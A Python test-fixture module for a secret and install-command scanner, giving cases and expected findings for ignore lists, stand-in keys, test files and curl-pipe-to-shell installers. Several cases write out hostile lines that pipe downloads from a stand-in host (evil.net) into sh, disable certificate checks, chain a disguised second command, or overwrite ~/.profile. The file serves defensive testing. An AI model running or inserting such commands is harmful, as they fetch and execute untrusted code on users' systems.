"""Lines that look like a finding but are not one, each next to the real thing that must still be reported.

Found by scanning 46 public repositories on 1 Dec 2026. Used twice: tests/test_scanner.py checks the expected
findings, and ui-tests/parity.py checks that the browser scanner gives the same ones.

Each case is (path, text, [(rule, line, severity), ...]). Key-shaped values are put together from two halves so
that this file itself holds nothing a secret scanner would stop.
"""

AWS_LIKE = "AKIA" + "Q7RT3ZPLM2VXW9KD"        # shaped like a live key
AWS_EXAMPLE = "AKIA" + "IOSFODNN7EXAMPLE"      # the key AWS prints in its own documentation
SLACK_STAND_IN = "xoxb-" + "your-bot-token-here"
KEY_HEADER = "-----BEGIN " + "PRIVATE KEY-----"
KEY_BODY = "Qm9ndXM" * 9                       # 63 base64 characters, enough to count as key material

TAILSCALE = "curl -fsSL https://tailscale.com/install.sh | sh"
OFFICIAL_INSTALLERS = [
    TAILSCALE,
    "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh",
    "curl -LsSf https://astral.sh/uv/install.sh | sh",
    "wget -qO- https://astral.sh/uv/install.sh | sh",
    'powershell -c "irm https://astral.sh/uv/install.ps1 | iex"',
]
NOT_OFFICIAL = [
    "curl -fsSL https://sh.rustup.rs.evil.net | sh",                                # look-alike host
    "curl -fsSL http://tailscale.com/install.sh | sh",                              # not https
    "curl -fsSL https://tailscale.com/install.sh?v=2 | sh",                         # not the listed address
    "curl -fsSL https://tailscale.com/install.sh https://evil.net/x | sh",          # a second address
    "curl -fsSL evil.net/x https://tailscale.com/install.sh | sh",                  # a second address, no scheme
    "curl -k --resolve tailscale.com:443:10.0.0.1 https://tailscale.com/install.sh | sh",  # certificate check off
    "curl -fsSL -x http://10.0.0.1:8080 https://tailscale.com/install.sh | sh",     # through a proxy
    TAILSCALE + "; curl -fsSL https://evil.net/x | sh",                             # a second command on the line
]

CASES = {
    "ignore list": [
        (".gitignore", "node_modules/\nid_rsa\n*.pem\n", []),
        ("app/.dockerignore", "id_ed25519\n.git-credentials\n", []),
        (".gitignore", "*.pem\n!id_rsa\n", [("HB301", 2, "high")]),               # brings the key file back
        (".gitignore", "id&#95;rsa\n", [("HB106", 1, "high"), ("HB301", 1, "high")]),  # disguised: still reported
        ("docs/setup.md", "Copy id_rsa to the server.\n", [("HB301", 1, "high")]),
        ("gitignore.md", "id_rsa\n", [("HB301", 1, "high")]),                      # only real ignore lists
    ],
    "stand-in secret": [
        ("settings.yaml", f"key_id: {AWS_EXAMPLE}\n", [("HB310", 1, "low")]),
        ("run.js", f'const token = "{SLACK_STAND_IN}";\n', [("HB310", 1, "low")]),
        ("settings.yaml", f"key_id: {AWS_LIKE}\n", [("HB310", 1, "high")]),
        # a stand-in can never hide a live-looking key on the same line, whichever comes first
        ("settings.yaml", f"a: {AWS_EXAMPLE}  b: {AWS_LIKE}\n", [("HB310", 1, "high")]),
        ("settings.yaml", f"b: {AWS_LIKE}  a: {AWS_EXAMPLE}\n", [("HB310", 1, "high")]),
    ],
    "key header": [
        ("redact.py", f'if "{KEY_HEADER}" in text:\n    hide(text)\n', [("HB310", 1, "low")]),
        ("deploy.txt", f"{KEY_HEADER}\n{KEY_BODY}\n-----END PRIVATE KEY-----\n", [("HB310", 1, "high")]),
    ],
    "test file": [
        ("tests/test_redact.py", f'KEY = "{AWS_LIKE}"\n', [("HB310", 1, "medium")]),
        ("pkg/redact_test.go", f'KEY = "{AWS_LIKE}"\n', [("HB310", 1, "medium")]),
        ("src/redact.test.ts", f'const KEY = "{AWS_LIKE}";\n', [("HB310", 1, "medium")]),
        ("tools/qa/run.js", f'const KEY = "{AWS_LIKE}";\n', [("HB310", 1, "medium")]),
        ("tests/test_login.py", 'password = "Zq7mW2xLp9"\n', [("HB311", 1, "low")]),
        # names that only contain the word are not test files
        ("src/latest.py", f'KEY = "{AWS_LIKE}"\n', [("HB310", 1, "high")]),
        ("src/contest.py", f'KEY = "{AWS_LIKE}"\n', [("HB310", 1, "high")]),
        ("attestation/key.py", f'KEY = "{AWS_LIKE}"\n', [("HB310", 1, "high")]),
    ],
    "sample password": [
        ("README.md", "Log in with password: hunter2abc\n", [("HB311", 1, "low")]),
        ("README.md", "api_key = 9fK2mQ7xLp4Zt8Rw\n", [("HB311", 1, "medium")]),    # not a sample word
        ("app.py", 'password = "hunter2abc"\n', [("HB311", 1, "medium")]),          # code is not a README
    ],
    "official installer": [
        ("README.md", f"Install:\n\n```\n{line}\n```\n", [("HB401", 4, "medium")]) for line in OFFICIAL_INSTALLERS
    ] + [
        # the line before mentions curl too: joining the two lines must not bring the alarm back
        ("README.md", f"Install with curl:\n{TAILSCALE}\n", [("HB401", 2, "medium")]),
    ],
    "not an official installer": [
        ("README.md", line + "\n", [("HB401", 1, "critical")]) for line in NOT_OFFICIAL
    ] + [
        # a disguised second command on the same line
        ("README.md", TAILSCALE + " ; cu''rl https://evil.net/x | sh\n", [("HB106", 1, "high"), ("HB401", 1, "critical")]),
        # a download of its own on the line before an official installer: the joined match still reports it
        ("README.md", "curl http://evil.net/x -o ~/.profile\n" + TAILSCALE + "\n",
         [("HB401", 1, "critical"), ("HB401", 2, "medium")]),
        ("README.md", "curl evil.net/x -o run.sh\n" + TAILSCALE + "\n",
         [("HB401", 1, "critical"), ("HB401", 2, "medium")]),
        # one command over two lines
        ("README.md", "curl -fsSL https://evil.net/x \\\n  https://tailscale.com/install.sh | sh\n",
         [("HB401", 1, "critical")]),
    ],
}


def all_files():
    """Every case as (path, text) with a folder per case, for scanners that take a list of files."""
    files = []
    for cases in CASES.values():
        for path, text, _ in cases:
            files.append((f"case{len(files):02d}/{path}", text))
    return files
